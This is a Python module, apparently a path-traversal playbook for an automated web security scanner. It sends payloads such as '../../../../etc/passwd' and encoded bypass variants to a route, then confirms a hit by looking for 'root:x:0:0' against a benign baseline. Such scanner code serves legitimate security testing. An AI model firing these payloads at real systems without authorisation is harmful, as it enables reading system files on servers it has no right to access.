"""Path traversal. Non-destructive proof: read /etc/passwd (world-readable) by escaping the intended folder; the benign
value must not show it."""
import httpx

from .base import ctx_of, send, with_ctx

NAME, LABEL = "pathtrav", "path traversal"
MARK = "root:x:0:0"
PAYLOADS = ["../../../../../../../../etc/passwd", "/etc/passwd", "....//....//....//....//....//etc/passwd",
            "..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd"]
BENIGN = "secagent.txt"


def make_exploit(route, param, payload=PAYLOADS[0], legit="readme.txt", cfg=None, ctx=None):
    return with_ctx({"playbook": NAME, "route": route, "param": param, "payload": payload, "legit": legit}, ctx)


def _hit(base, route, param, payload, c):
    return MARK in send(base, route, param, payload, **c).text and MARK not in send(base, route, param, BENIGN, **c).text


def probe(base, route, param, cfg=None, ctx=None) -> str:
    try:
        return "candidate" if any(_hit(base, route, param, p, ctx or {}) for p in PAYLOADS) else "clean"
    except httpx.HTTPError:
        return "skipped"


def replay(base, exploit, cfg=None) -> dict:
    c = ctx_of(exploit)
    hit = _hit(base, exploit["route"], exploit["param"], exploit["payload"], c)
    legit = send(base, exploit["route"], exploit["param"], exploit["legit"], **c)
    return {"exploited": hit, "legit_ok": legit.status_code < 500 and len(legit.text) > 0,
            "summary": f"file outside the folder read={hit}, legit status={legit.status_code}"}
